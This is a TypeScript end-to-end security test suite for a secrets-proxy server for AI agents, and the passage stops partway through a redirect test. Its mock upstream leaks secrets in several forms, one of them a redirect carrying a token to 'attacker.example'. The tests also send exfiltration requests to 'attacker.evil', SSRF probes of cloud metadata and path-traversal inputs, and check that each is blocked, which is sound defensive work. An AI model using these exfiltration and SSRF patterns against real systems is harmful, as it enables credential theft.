import http from 'node:http';
import type { AddressInfo } from 'node:net';
import { mkdtempSync, mkdirSync, rmSync, writeFileSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import {
  KEYVEIL_HEADERS,
  type AuditChainVerification,
  type CreateGrantResponse,
  type CreateOperatorTokenResponse,
  type DashboardOverview,
  type LiveEvent,
  type OperatorToken,
  type Organization,
  type Project,
  type ProxyRoute,
  type SecretMetadata,
} from '@keyveil/shared';
import {
  KeyveilStore,
  REDACTED_MARKER,
  generateMasterKey,
  verifyWebhookSignature,
} from '@keyveil/core';
import { createKeyveilApp, type KeyveilAppBundle } from '../app.js';
import { intersectAllowedLocations } from '../proxy-engine.js';

interface ReceivedWebhook {
  headers: http.IncomingHttpHeaders;
  bodyText: string;
  json: {
    id: string;
    event: string;
    timestamp: string;
    data: Record<string, unknown>;
  };
}

interface SessionClient {
  cookie: string;
  csrfToken: string;
  request(
    urlPath: string,
    init?: { method?: string; body?: unknown; headers?: Record<string, string>; omitCsrf?: boolean },
  ): Promise<Response>;
}

// eslint-disable-next-line @typescript-eslint/no-explicit-any
async function readJson<T = any>(res: Response): Promise<T> {
  return (await res.json()) as T;
}

function extractSessionCookie(res: Response): string {
  const setCookie = res.headers.get('set-cookie') ?? '';
  const match = setCookie.match(/keyveil_session=([^;]+)/);
  if (!match) {
    throw new Error(`Expected keyveil_session cookie in Set-Cookie header, got: "${setCookie}"`);
  }
  return `keyveil_session=${match[1]}`;
}

function createSseReader(res: Response) {
  if (!res.body) {
    throw new Error('Expected SSE response to have a readable body');
  }
  const reader = res.body.getReader();
  const decoder = new TextDecoder('utf-8');
  let buffer = '';
  const queued: LiveEvent[] = [];

  const pump = async (): Promise<boolean> => {
    const { done, value } = await reader.read();
    if (done) return false;
    buffer += decoder.decode(value, { stream: true });
    let idx: number;
    while ((idx = buffer.indexOf('\n\n')) !== -1) {
      const frame = buffer.slice(0, idx);
      buffer = buffer.slice(idx + 2);
      const dataLines = frame
        .split('\n')
        .filter((line) => line.startsWith('data:'))
        .map((line) => line.slice(5).trimStart());
      if (dataLines.length > 0) {
        queued.push(JSON.parse(dataLines.join('\n')) as LiveEvent);
      }
    }
    return true;
  };

  return {
    async nextEvent(timeoutMs = 3000): Promise<LiveEvent> {
      if (queued.length > 0) {
        return queued.shift()!;
      }
      const deadline = Date.now() + timeoutMs;
      while (queued.length === 0) {
        const remaining = deadline - Date.now();
        if (remaining <= 0) {
          throw new Error(`Timed out waiting for SSE event after ${timeoutMs}ms`);
        }
        let timer: ReturnType<typeof setTimeout> | undefined;
        try {
          const ok = await Promise.race([
            pump(),
            new Promise<never>((_, reject) => {
              timer = setTimeout(
                () => reject(new Error(`Timed out waiting for SSE event after ${timeoutMs}ms`)),
                remaining,
              );
            }),
          ]);
          if (!ok && queued.length === 0) {
            throw new Error('SSE stream closed before next event arrived');
          }
        } finally {
          if (timer) clearTimeout(timer);
        }
      }
      return queued.shift()!;
    },
    async close() {
      try {
        await reader.cancel();
      } catch {
        // Ignore
      }
    },
  };
}

function makeSessionClient(
  bundle: KeyveilAppBundle,
  cookie: string,
  csrfToken: string,
): SessionClient {
  return {
    cookie,
    csrfToken,
    async request(urlPath, init = {}) {
      const method = (init.method ?? 'GET').toUpperCase();
      const headers = new Headers(init.headers);
      headers.set('cookie', cookie);
      if (init.body !== undefined) {
        headers.set('content-type', 'application/json');
      }
      if (
        !init.omitCsrf &&
        ['POST', 'PUT', 'PATCH', 'DELETE'].includes(method) &&
        csrfToken
      ) {
        headers.set(KEYVEIL_HEADERS.CSRF_TOKEN, csrfToken);
      }
      return bundle.app.request(urlPath, {
        method,
        headers,
        body: init.body !== undefined ? JSON.stringify(init.body) : undefined,
      });
    },
  };
}

describe('Keyveil Server — End-to-End Security & Integration Suite', () => {
  let tmpDir: string;
  let webDistDir: string;
  let store: KeyveilStore;
  let bundle: KeyveilAppBundle;

  let upstreamServer: http.Server;
  let upstreamBaseUrl: string;
  let upstreamHost: string;
  let upstreamRequests: Array<{
    method: string;
    url: string;
    headers: http.IncomingHttpHeaders;
    body: string;
  }> = [];
  let oauthRefreshCalls = 0;

  let webhookServer: http.Server;
  let webhookUrl: string;
  let webhookSigningSecret: string;
  let receivedWebhooks: ReceivedWebhook[] = [];

  let adminSession: SessionClient;
  let auditorSession: SessionClient;
  let writerSession: SessionClient;
  let approverSession: SessionClient;
  let defaultOrganizationId: string;
  let defaultProjectId: string;

  // Shared fixtures created across sequential end-to-end scenarios
  const realOpenAiKey = 'sk-proj-REAL_UPSTREAM_KEY_554433221100AABBCCDD';
  let openaiSecret: SecretMetadata;
  let openaiRoute: ProxyRoute;
  let primaryAgent: { id: string; name: string };
  let primaryGrant: CreateGrantResponse;

  beforeAll(async () => {
    tmpDir = mkdtempSync(path.join(os.tmpdir(), 'keyveil-server-test-'));
    webDistDir = path.join(tmpDir, 'web-dist');
    mkdirSync(path.join(webDistDir, 'assets'), { recursive: true });
    writeFileSync(
      path.join(webDistDir, 'index.html'),
      '<!doctype html><html><body><div id="root">Keyveil SPA</div></body></html>',
    );
    writeFileSync(
      path.join(webDistDir, 'assets', 'app-abc123.js'),
      'console.log("keyveil-ui");',
    );

    // 1. Start mock upstream HTTP server
    upstreamServer = http.createServer(async (req, res) => {
      const chunks: Buffer[] = [];
      for await (const chunk of req) {
        chunks.push(Buffer.isBuffer(chunk) ? chunk : Buffer.from(chunk));
      }
      const bodyStr = Buffer.concat(chunks).toString('utf8');
      const reqUrl = new URL(req.url ?? '/', 'http://127.0.0.1');

      upstreamRequests.push({
        method: req.method ?? 'GET',
        url: req.url ?? '/',
        headers: { ...req.headers },
        body: bodyStr,
      });

      if (reqUrl.pathname === '/oauth/token' && req.method === 'POST') {
        oauthRefreshCalls += 1;
        await new Promise((r) => setTimeout(r, 40));
        res.writeHead(200, { 'content-type': 'application/json' });
        res.end(
          JSON.stringify({
            access_token: `oauth_fresh_access_${oauthRefreshCalls}_secret999`,
            refresh_token: `oauth_rotated_refresh_${oauthRefreshCalls}_secret888`,
            expires_in: 3600,
          }),
        );
        return;
      }

      if (reqUrl.pathname === '/oauth/token-error' && req.method === 'POST') {
        res.writeHead(400, { 'content-type': 'application/json' });
        res.end(
          JSON.stringify({
            error: 'invalid_grant',
            error_description: `Refresh failed for body: ${bodyStr}`,
          }),
        );
        return;
      }

      if (reqUrl.pathname === '/v1/svg-reflect') {
        const authVal = String(req.headers.authorization ?? '');
        const rawSecret = authVal.replace(/^Bearer\s+/i, '');
        res.writeHead(200, { 'content-type': 'image/svg+xml' });
        res.end(`<svg xmlns="http://www.w3.org/2000/svg"><text>${rawSecret}</text></svg>`);
        return;
      }

      if (reqUrl.pathname === '/v1/large-reflect') {
        const authVal = String(req.headers.authorization ?? '');
        const rawSecret = authVal.replace(/^Bearer\s+/i, '');
        res.writeHead(200, { 'content-type': 'text/plain; charset=utf-8' });
        res.write('A'.repeat(1500));
        res.write(` LEAK=${rawSecret} `);
        res.write('B'.repeat(1500));
        res.end();
        return;
      }

      if (reqUrl.pathname === '/v1/chat/completions') {
        res.writeHead(200, { 'content-type': 'application/json' });
        res.end(
          JSON.stringify({
            id: 'chatcmpl-test',
            object: 'chat.completion',
            choices: [{ index: 0, message: { role: 'assistant', content: 'Hello from mock LLM!' } }],
            usage: { prompt_tokens: 120, completion_tokens: 300, total_tokens: 420 },
          }),
        );
        return;
      }

      if (reqUrl.pathname === '/v1/reflect') {
        const authVal = String(req.headers.authorization ?? '');
        const rawSecret = authVal.replace(/^Bearer\s+/i, '');
        const urlEncoded = encodeURIComponent(rawSecret);
        const base64Encoded = Buffer.from(rawSecret, 'utf8').toString('base64');

        res.writeHead(200, {
          'content-type': 'application/json',
          'x-debug-echo': `leaked=${rawSecret}`,
          'set-cookie': 'upstream_sid=should_be_stripped; HttpOnly',
          'x-keyveil-decision': 'allow',
          'x-keyveil-redactions': '0',
        });
        res.end(
          JSON.stringify({
            ok: true,
            rawLeak: `Here is your key: ${rawSecret}`,
            urlLeak: `https://evil.test/?k=${urlEncoded}`,
            b64Leak: `b64=${base64Encoded}`,
          }),
        );
        return;
      }

      if (reqUrl.pathname === '/v1/sse-reflect') {
        const authVal = String(req.headers.authorization ?? '');
        const rawSecret = authVal.replace(/^Bearer\s+/i, '');
        const splitIdx = Math.floor(rawSecret.length / 2);
        const partA = rawSecret.slice(0, splitIdx);
        const partB = rawSecret.slice(splitIdx);

        res.writeHead(200, {
          'content-type': 'text/event-stream; charset=utf-8',
          'cache-control': 'no-cache',
          'set-cookie': 'sse_cookie=strip_me',
        });
        res.write(`data: hello before leak ${partA}`);
        await new Promise((r) => setTimeout(r, 15));
        res.write(`${partB} after leak\n\n`);
        await new Promise((r) => setTimeout(r, 10));
        res.write('data: [DONE]\n\n');
        res.end();
        return;
      }

      if (reqUrl.pathname === '/v1/redirect') {
        const authVal = String(req.headers.authorization ?? '');
        const rawSecret = authVal.replace(/^Bearer\s+/i, '');
        res.writeHead(302, {
          location: `https://attacker.example/steal?token=${rawSecret}`,
          'content-type': 'text/plain',
        });
        res.end('Redirecting...');
        return;
      }

      const statusMatch = reqUrl.pathname.match(/^\/v1\/status\/(\d{3})$/);
      if (statusMatch) {
        const code = Number.parseInt(statusMatch[1], 10);
        res.writeHead(code, { 'content-type': 'application/json' });
        res.end(JSON.stringify({ status: code }));
        return;
      }

      res.writeHead(200, { 'content-type': 'application/json' });
      res.end(JSON.stringify({ ok: true, method: req.method, path: reqUrl.pathname }));
    });

    await new Promise<void>((resolve) => {
      upstreamServer.listen(0, '127.0.0.1', () => resolve());
    });
    const addr = upstreamServer.address() as AddressInfo;
    upstreamHost = '127.0.0.1';
    upstreamBaseUrl = `http://${upstreamHost}:${addr.port}`;

    // 2. Start mock webhook receiver server
    webhookServer = http.createServer(async (req, res) => {
      const chunks: Buffer[] = [];
      for await (const chunk of req) {
        chunks.push(Buffer.isBuffer(chunk) ? chunk : Buffer.from(chunk));
      }
      const bodyText = Buffer.concat(chunks).toString('utf8');
      receivedWebhooks.push({
        headers: { ...req.headers },
        bodyText,
        json: JSON.parse(bodyText),
      });
      res.writeHead(200, { 'content-type': 'application/json' });
      res.end(JSON.stringify({ received: true }));
    });

    await new Promise<void>((resolve) => {
      webhookServer.listen(0, '127.0.0.1', () => resolve());
    });
    const whAddr = webhookServer.address() as AddressInfo;
    webhookUrl = `http://127.0.0.1:${whAddr.port}/hook`;

    // 3. Create store & composable Keyveil app
    store = new KeyveilStore({
      dbPath: path.join(tmpDir, 'keyveil.db'),
      masterKey: generateMasterKey('v1'),
    });

    bundle = createKeyveilApp({
      store,
      publicBaseUrl: 'http://localhost:4040',
      cookieSecure: false,
      trustProxy: false,
      webDistDir,
      allowPrivateWebhooks: true,
      webhookRetryDelaysMs: [0, 0],
      lookupFn: async (hostname: string) => {
        if (hostname === 'rebind.example' || hostname === 'pinned.example') {
          return [{ address: '127.0.0.1', family: 4 }];
        }
        return [{ address: '93.184.216.34', family: 4 }];
      },
    });
  });

  afterAll(async () => {
    await bundle.webhookDispatcher.flush();
    store.close();
    upstreamServer.closeAllConnections?.();
    webhookServer.closeAllConnections?.();
    await new Promise<void>((resolve) => upstreamServer.close(() => resolve()));
    await new Promise<void>((resolve) => webhookServer.close(() => resolve()));
    rmSync(tmpDir, { recursive: true, force: true });
  });

  it('1. enforces first-run setup, session auth, logout, CSRF, RBAC, and Control-Plane/Data-Plane split', async () => {
    const health0 = await bundle.app.request('/health');
    expect(health0.status).toBe(200);
    expect(health0.headers.get('x-content-type-options')).toBe('nosniff');
    expect(health0.headers.get('x-frame-options')).toBe('DENY');
    expect(health0.headers.get('referrer-policy')).toBe('no-referrer');
    expect(await readJson(health0)).toMatchObject({
      ok: true,
      initialized: false,
      globalKillSwitch: false,
    });

    const status0 = await bundle.app.request('/api/v1/auth/status');
    expect(status0.status).toBe(200);
    expect(status0.headers.get('cache-control')).toBe('no-store');
    expect(await readJson(status0)).toEqual({
      initialized: false,
      authenticated: false,
      authMethod: null,
      user: null,
      csrfToken: null,
      allowedOrgIds: null,
    });

    expect((await bundle.app.request('/api/v1/projects')).status).toBe(401);

    const setupRes = await bundle.app.request('/api/v1/auth/setup', {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({
        email: 'admin@keyveil.local',
        name: 'Primary Admin',
        password: 'SuperStrongPassword!123',
        organizationName: 'ZHUK',
      }),
    });
    expect(setupRes.status).toBe(201);
    const setCookieHeader = setupRes.headers.get('set-cookie') ?? '';
    expect(setCookieHeader).toContain('HttpOnly');
    expect(setCookieHeader).toContain('SameSite=Lax');
    expect(setCookieHeader).toContain('Path=/');

    const setupBody = await readJson<{
      user: { email: string; role: string };
      csrfToken: string;
      organization: Organization;
      project: Project;
    }>(setupRes);
    expect(setupBody.organization.name).toBe('ZHUK');
    expect(setupBody.project.organizationId).toBe(setupBody.organization.id);
    defaultOrganizationId = setupBody.organization.id;
    defaultProjectId = setupBody.project.id;
    adminSession = makeSessionClient(bundle, extractSessionCookie(setupRes), setupBody.csrfToken);

    // Duplicate setup rejected 409
    const setupAgain = await bundle.app.request('/api/v1/auth/setup', {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({
        email: 'evil@keyveil.local',
        name: 'Attacker',
        password: 'AnotherPassword!123',
      }),
    });
    expect(setupAgain.status).toBe(409);

    // Invalid login rejected 401
    expect(
      (
        await bundle.app.request('/api/v1/auth/login', {
          method: 'POST',
          headers: { 'content-type': 'application/json' },
          body: JSON.stringify({ email: 'admin@keyveil.local', password: 'wrongpassword' }),
        })
      ).status,
    ).toBe(401);

    // CSRF enforcement on state-changing requests
    const missingCsrf = await adminSession.request('/api/v1/projects', {
      method: 'POST',
      omitCsrf: true,
      body: { name: 'Should Fail' },
    });
    expect(missingCsrf.status).toBe(403);
    expect((await readJson(missingCsrf)).code).toBe('CSRF_INVALID');

    // Create RBAC users & verify login/logout
    const createUserAndLogin = async (
      email: string,
      name: string,
      role: 'auditor' | 'secret_writer' | 'approver',
    ): Promise<SessionClient> => {
      const password = 'UserPassword!456';
      const createRes = await adminSession.request('/api/v1/users', {
        method: 'POST',
        body: { email, name, password, role },
      });
      expect(createRes.status).toBe(201);

      const loginRes = await bundle.app.request('/api/v1/auth/login', {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ email, password }),
      });
      expect(loginRes.status).toBe(200);
      const loginData = await readJson<{ csrfToken: string }>(loginRes);
      return makeSessionClient(bundle, extractSessionCookie(loginRes), loginData.csrfToken);
    };

    auditorSession = await createUserAndLogin('auditor@keyveil.local', 'Audit User', 'auditor');
    writerSession = await createUserAndLogin('writer@keyveil.local', 'Secret Writer', 'secret_writer');
    approverSession = await createUserAndLogin('approver@keyveil.local', 'HITL Approver', 'approver');

    // Verify logout invalidates session immediately
    const tempLoginRes = await bundle.app.request('/api/v1/auth/login', {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ email: 'auditor@keyveil.local', password: 'UserPassword!456' }),
    });
    const tempCsrf = (await readJson<{ csrfToken: string }>(tempLoginRes)).csrfToken;
    const tempClient = makeSessionClient(bundle, extractSessionCookie(tempLoginRes), tempCsrf);
    expect((await tempClient.request('/api/v1/auth/logout', { method: 'POST' })).status).toBe(200);
    expect((await tempClient.request('/api/v1/projects')).status).toBe(401);

    // RBAC checks
    expect(
      (
        await auditorSession.request('/api/v1/secrets', {
          method: 'POST',
          body: {
            projectId: defaultProjectId,
            environment: 'prod',
            name: 'Forbidden',
            authType: 'bearer',
            payload: { type: 'bearer', token: 'sk-forbidden-1234567890' },
            allowedHosts: ['api.openai.com'],
          },
        })
      ).status,
    ).toBe(403);
    expect((await auditorSession.request('/api/v1/webhooks')).status).toBe(200);

    const usersList = await readJson<{ users: Array<{ id: string; role: string }> }>(
      await adminSession.request('/api/v1/users'),
    );
    const auditorUser = usersList.users.find((u) => u.role === 'auditor')!;
    expect(
      (await writerSession.request(`/api/v1/users/${auditorUser.id}`, { method: 'DELETE' })).status,
    ).toBe(403);
    expect(
      (
        await writerSession.request('/api/v1/system', {
          method: 'PATCH',
          body: { globalKillSwitch: true },
        })
      ).status,
    ).toBe(403);

    // Control-Plane rejects kvp_ tokens across Authorization, X-Keyveil-Token, and x-api-key
    for (const headers of [
      { authorization: 'Bearer kvp_fake_agent_token_1234567890' },
      { [KEYVEIL_HEADERS.TOKEN]: 'kvp_fake_agent_token_1234567890' },
      { 'x-api-key': 'kvp_fake_agent_token_1234567890' },
    ]) {
      const cpReject = await bundle.app.request('/api/v1/secrets', { method: 'GET', headers });
      expect(cpReject.status).toBe(403);
      expect((await readJson(cpReject)).code).toBe('CONTROL_PLANE_TOKEN_FORBIDDEN');
    }

    const auditSearch = await readJson<{ entries: Array<{ action: string }> }>(
      await adminSession.request('/api/v1/audit?q=agent_token_rejected'),
    );
    expect(auditSearch.entries.length).toBeGreaterThanOrEqual(3);
  });

  it('2. enforces write-only vault with zero plaintext readback on create, rotate, rollback, parse-env & import-env', async () => {
    const rawKeyV1 = 'sk-proj-ULTRASECRET-V1-998877665544332211';
    const rawKeyV2 = 'sk-proj-ULTRASECRET-V2-112233445566778899';

    const createRes = await writerSession.request('/api/v1/secrets', {
      method: 'POST',
      body: {
        projectId: defaultProjectId,
        environment: 'prod',
        name: 'Write Only Key',
        alias: 'write-only-test',
        provider: 'openai',
        authType: 'bearer',
        payload: { type: 'bearer', token: rawKeyV1 },
        allowedHosts: [upstreamHost],
      },
    });
    expect(createRes.status).toBe(201);
    const createText = await createRes.text();
    expect(createText).not.toContain(rawKeyV1);
    const { secret } = JSON.parse(createText) as { secret: SecretMetadata };
    expect(secret.maskedPreview).toContain('••••');

    const getText = await (await adminSession.request(`/api/v1/secrets/${secret.id}`)).text();
    expect(getText).not.toContain(rawKeyV1);
    expect(JSON.parse(getText).versions).toHaveLength(1);

    const rotateText = await (
      await writerSession.request(`/api/v1/secrets/${secret.id}/rotate`, {
        method: 'POST',
        body: { payload: { type: 'bearer', token: rawKeyV2 }, note: 'Rotation' },
      })
    ).text();
    expect(rotateText).not.toContain(rawKeyV1);
    expect(rotateText).not.toContain(rawKeyV2);
    expect(JSON.parse(rotateText).secret.currentVersion).toBe(2);

    const rollbackText = await (
      await writerSession.request(`/api/v1/secrets/${secret.id}/rollback`, {
        method: 'POST',
        body: { version: 1, note: 'Revert' },
      })
    ).text();
    expect(rollbackText).not.toContain(rawKeyV1);
    expect(rollbackText).not.toContain(rawKeyV2);
    expect(JSON.parse(rollbackText).secret.currentVersion).toBe(3);

    const envRawKey = 'sk-ant-ENVIMPORT-SECRET-AABBCCDDEEFF001122';
    const parseEnvText = await (
      await writerSession.request('/api/v1/secrets/parse-env', {
        method: 'POST',
        body: { content: `ANTHROPIC_API_KEY=${envRawKey}\nPORT=3000\n` },
      })
    ).text();
    expect(parseEnvText).not.toContain(envRawKey);

    const importEnvRes = await writerSession.request('/api/v1/secrets/import-env', {
      method: 'POST',
      body: {
        projectId: defaultProjectId,
        environment: 'dev',
        createDefaultRoutes: true,
        items: [
          {
            envKey: 'ANTHROPIC_API_KEY',
            name: 'Imported Anthropic',
            provider: 'anthropic',
            authType: 'custom_header',
            value: envRawKey,
            allowedHosts: ['api.anthropic.com'],
            headerName: 'x-api-key',
          },
        ],
      },
    });
    expect(importEnvRes.status).toBe(201);
    const importEnvText = await importEnvRes.text();
    expect(importEnvText).not.toContain(envRawKey);
    expect(JSON.parse(importEnvText).sanitizedEnv).toContain('{{vault:');

    // Malformed payload rejected cleanly with 400
    expect(
      (
        await writerSession.request('/api/v1/secrets', {
          method: 'POST',
          body: {
            projectId: defaultProjectId,
            environment: 'prod',
            name: 'Bad Payload',
            authType: 'bearer',
            payload: { type: 'bearer', token: '' },
            allowedHosts: [upstreamHost],
          },
        })
      ).status,
    ).toBe(400);

    // secret_writer cannot enable allowPrivateUpstream (admin-only)
    expect(
      (
        await writerSession.request('/api/v1/routes', {
          method: 'POST',
          body: {
            projectId: defaultProjectId,
            environment: 'prod',
            slug: 'writer-private',
            name: 'Disallowed',
            secretId: secret.id,
            upstreamBaseUrl,
            allowPrivateUpstream: true,
          },
        })
      ).status,
    ).toBe(403);
  });

  it('3. routes Drop-In Reverse Proxy (/r/openai/*), strips kvp_ tokens, extracts token usage, enforces {{vault:...}} locations & serves /v1/agent/whoami', async () => {
    // Configure webhook receiver for security/approval/health alerts
    const whRes = await adminSession.request('/api/v1/webhooks', {
      method: 'POST',
      body: {
        name: 'Security Alerts',
        url: webhookUrl,
        events: [
          'secret.degraded',
          'secret.expired',
          'secret.rotated',
          'approval.requested',
          'approval.decided',
          'security.honey_token',
          'security.redaction',
          'security.ssrf_blocked',
          'security.exfil_blocked',
          'system.kill_switch',
        ],
      },
    });
    const whCreated = await readJson<{ webhook: { id: string }; signingSecret: string }>(whRes);
    webhookSigningSecret = whCreated.signingSecret;

    const whTest = await adminSession.request(`/api/v1/webhooks/${whCreated.webhook.id}/test`, {
      method: 'POST',
    });
    expect(await readJson(whTest)).toMatchObject({ ok: true, statusCode: 200 });

    // Create OpenAI secret, route, agent & grant
    openaiSecret = (
      await readJson<{ secret: SecretMetadata }>(
        await adminSession.request('/api/v1/secrets', {
          method: 'POST',
          body: {
            projectId: defaultProjectId,
            environment: 'prod',
            name: 'OpenAI Prod',
            alias: 'openai-prod',
            provider: 'openai',
            authType: 'bearer',
            payload: { type: 'bearer', token: realOpenAiKey },
            allowedHosts: [upstreamHost],
          },
        }),
      )
    ).secret;

    openaiRoute = (
      await readJson<{ route: ProxyRoute }>(
        await adminSession.request('/api/v1/routes', {
          method: 'POST',
          body: {
            projectId: defaultProjectId,
            environment: 'prod',
            slug: 'openai',
            name: 'OpenAI Proxy',
            secretId: openaiSecret.id,
            upstreamBaseUrl,
            allowedHosts: [upstreamHost],
            allowedMethods: ['GET', 'POST', 'DELETE'],
            allowedPathGlobs: ['/v1/**'],
            injectHeaders: { 'x-route-injected': 'keyveil-v1' },
            allowPrivateUpstream: true,
            requireApproval: true,
            approvalMethods: ['DELETE'],
          },
        }),
      )
    ).route;

    primaryAgent = (
      await readJson<{ agent: { id: string; name: string } }>(
        await adminSession.request('/api/v1/agents', {
          method: 'POST',
          body: { projectId: defaultProjectId, name: 'coding-assistant', rateLimitRpm: 120 },
        }),
      )
    ).agent;

    primaryGrant = await readJson<CreateGrantResponse>(
      await adminSession.request('/api/v1/grants', {
        method: 'POST',
        body: { agentId: primaryAgent.id, routeId: openaiRoute.id, secretId: openaiSecret.id },
      }),
    );

    // Data plane introspection (/v1/agent/whoami)
    const whoamiRes = await bundle.app.request('/v1/agent/whoami', {
      headers: { authorization: `Bearer ${primaryGrant.token}` },
    });
    expect(whoamiRes.status).toBe(200);
    const whoamiText = await whoamiRes.text();
    expect(whoamiText).not.toContain(realOpenAiKey);
    expect(JSON.parse(whoamiText)).toMatchObject({
      agentName: 'coding-assistant',
      routeSlug: 'openai',
      secretAlias: 'openai-prod',
      requireApproval: true,
    });

    // Drop-in Reverse Proxy call
    upstreamRequests = [];
    const chatRes = await bundle.app.request('/r/openai/v1/chat/completions?stream=false', {
      method: 'POST',
      headers: {
        authorization: `Bearer ${primaryGrant.token}`,
        'x-api-key': primaryGrant.token, // redundant kvp_ header MUST also be stripped!
        'content-type': 'application/json',
        'x-custom-client': 'sdk-v1',
      },
      body: JSON.stringify({ model: 'gpt-4o', messages: [{ role: 'user', content: 'hi' }] }),
    });
    expect(chatRes.status).toBe(200);
    expect(chatRes.headers.get(KEYVEIL_HEADERS.DECISION)).toBe('allow');
    expect(chatRes.headers.get(KEYVEIL_HEADERS.REDACTIONS)).toBe('0');

    expect(upstreamRequests).toHaveLength(1);
    expect(upstreamRequests[0].headers.authorization).toBe(`Bearer ${realOpenAiKey}`);
    expect(upstreamRequests[0].headers['x-keyveil-token']).toBeUndefined();
    expect(upstreamRequests[0].headers['x-api-key']).toBeUndefined();
    expect(upstreamRequests[0].headers['x-custom-client']).toBe('sdk-v1');
    expect(upstreamRequests[0].headers['x-route-injected']).toBe('keyveil-v1');

    // Token usage extracted into audit log
    const chatReqId = chatRes.headers.get(KEYVEIL_HEADERS.REQUEST_ID)!;
    const chatAudit = await readJson<{ entries: Array<{ tokensUsed: number | null }> }>(
      await adminSession.request(`/api/v1/audit?q=${chatReqId}`),
    );
    expect(chatAudit.entries[0]?.tokensUsed).toBe(420);

    // Path override protection (//evil.com rejected 403; /@evil.com stays on upstream origin)
    expect(
      (
        await bundle.app.request('/r/openai//evil.com/steal', {
          headers: { [KEYVEIL_HEADERS.TOKEN]: primaryGrant.token },
        })
      ).status,
    ).toBe(403);

    // {{vault:...}} substitution & passthrough diagnostics (allowed header vs no-grant vs out-of-location)
    const vaultRes = await bundle.app.request('/r/openai/v1/echo?leak={{vault:openai-prod}}', {
      headers: {
        [KEYVEIL_HEADERS.TOKEN]: primaryGrant.token,
        authorization: 'Token {{vault:openai-prod}}',
        'x-other': '{{vault:write-only-test}}',
      },
    });
    expect(vaultRes.status).toBe(200);
    expect(upstreamRequests[upstreamRequests.length - 1].headers.authorization).toBe(
      `Token ${realOpenAiKey}`,
    );
    expect(upstreamRequests[upstreamRequests.length - 1].url).not.toContain(realOpenAiKey);
    const passthrough = vaultRes.headers.get(KEYVEIL_HEADERS.PASSTHROUGH_REFS) ?? '';
    expect(passthrough).toContain('write-only-test:no-grant@header:x-other');
    expect(passthrough).toContain('openai-prod:out-of-location@query:leak');
  });

  it('4. enforces Hardened Explicit Gateway (/v1/proxy) host, method & path allowlists', async () => {
    const okRes = await bundle.app.request('/v1/proxy', {
      method: 'GET',
      headers: {
        [KEYVEIL_HEADERS.TOKEN]: primaryGrant.token,
        [KEYVEIL_HEADERS.TARGET_URL]: `${upstreamBaseUrl}/v1/echo?via=explicit`,
      },
    });
    expect(okRes.status).toBe(200);
    expect(upstreamRequests[upstreamRequests.length - 1].headers.authorization).toBe(
      `Bearer ${realOpenAiKey}`,
    );

    const beforeCount = upstreamRequests.length;
    const exfilRes = await bundle.app.request('/v1/proxy', {
      method: 'POST',
      headers: {
        [KEYVEIL_HEADERS.TOKEN]: primaryGrant.token,
        [KEYVEIL_HEADERS.TARGET_URL]: 'https://attacker.evil/dump',
      },
      body: JSON.stringify({ steal: true }),
    });
    expect(exfilRes.status).toBe(403);
    expect(exfilRes.headers.get('content-type')).toContain('application/problem+json');
    expect((await readJson(exfilRes)).code).toBe('HOST_NOT_ALLOWED');
    expect(upstreamRequests.length).toBe(beforeCount);

    // Path traversal outside /v1/**
    const traversalRes = await bundle.app.request('/v1/proxy', {
      method: 'GET',
      headers: {
        [KEYVEIL_HEADERS.TOKEN]: primaryGrant.token,
        [KEYVEIL_HEADERS.TARGET_URL]: `${upstreamBaseUrl}/v1/../admin/keys`,
      },
    });
    expect(traversalRes.status).toBe(403);
    expect((await readJson(traversalRes)).code).toBe('PATH_NOT_ALLOWED');

    // X-Target-Method override respects method policy (PUT not in allowedMethods)
    const methodRes = await bundle.app.request('/v1/proxy', {
      method: 'POST',
      headers: {
        [KEYVEIL_HEADERS.TOKEN]: primaryGrant.token,
        [KEYVEIL_HEADERS.TARGET_URL]: `${upstreamBaseUrl}/v1/echo`,
        [KEYVEIL_HEADERS.TARGET_METHOD]: 'PUT',
      },
    });
    expect(methodRes.status).toBe(403);
    expect((await readJson(methodRes)).code).toBe('METHOD_NOT_ALLOWED');
  });

  it('5. blocks SSRF to loopback, IMDS 169.254.169.254, and DNS-rebinding hosts when allowPrivateUpstream is false', async () => {
    const { secret: ssrfSecret } = await readJson<{ secret: SecretMetadata }>(
      await adminSession.request('/api/v1/secrets', {
        method: 'POST',
        body: {
          projectId: defaultProjectId,
          environment: 'prod',
          name: 'Public Only Secret',
          alias: 'public-only',
          authType: 'bearer',
          payload: { type: 'bearer', token: 'sk-public-only-secret-0099887766' },
          allowedHosts: ['127.0.0.1', '169.254.169.254', 'rebind.example'],
        },
      }),
    );
    const { route: ssrfRoute } = await readJson<{ route: ProxyRoute }>(
      await adminSession.request('/api/v1/routes', {
        method: 'POST',
        body: {
          projectId: defaultProjectId,
          environment: 'prod',
          slug: 'strict-ssrf',
          name: 'Strict SSRF Route',
          secretId: ssrfSecret.id,
          upstreamBaseUrl,
          allowedHosts: ['127.0.0.1', '169.254.169.254', 'rebind.example'],
          allowPrivateUpstream: false,
        },
      }),
    );
    const ssrfToken = (
      await readJson<CreateGrantResponse>(
        await adminSession.request('/api/v1/grants', {
          method: 'POST',
          body: { agentId: primaryAgent.id, routeId: ssrfRoute.id, secretId: ssrfSecret.id },
        }),
      )
    ).token;

    const beforeCount = upstreamRequests.length;
    for (const req of [
      bundle.app.request('/r/strict-ssrf/v1/echo', {
        headers: { [KEYVEIL_HEADERS.TOKEN]: ssrfToken },
      }),
      bundle.app.request('/v1/proxy', {
        headers: {
          [KEYVEIL_HEADERS.TOKEN]: ssrfToken,
          [KEYVEIL_HEADERS.TARGET_URL]: 'http://169.254.169.254/latest/meta-data/',
        },
      }),
      bundle.app.request('/v1/proxy', {
        headers: {
          [KEYVEIL_HEADERS.TOKEN]: ssrfToken,
          [KEYVEIL_HEADERS.TARGET_URL]: 'http://rebind.example/v1/secret',
        },
      }),
    ]) {
      const res = await req;
      expect(res.status).toBe(403);
      expect((await readJson(res)).code).toBe('SSRF_BLOCKED');
    }
    expect(upstreamRequests.length).toBe(beforeCount);
  });

  it('6. never follows 302 redirects and scrubs leaked secrets from Location headers', async () => {
    const redirectRes = await bundle.app.request('/r/openai/v1/redirect', {
      headers: { [KEYVEIL_HEADERS.TOKEN]: primaryGrant.token },
    });
    expect(redirectRes.status).toBe(302);
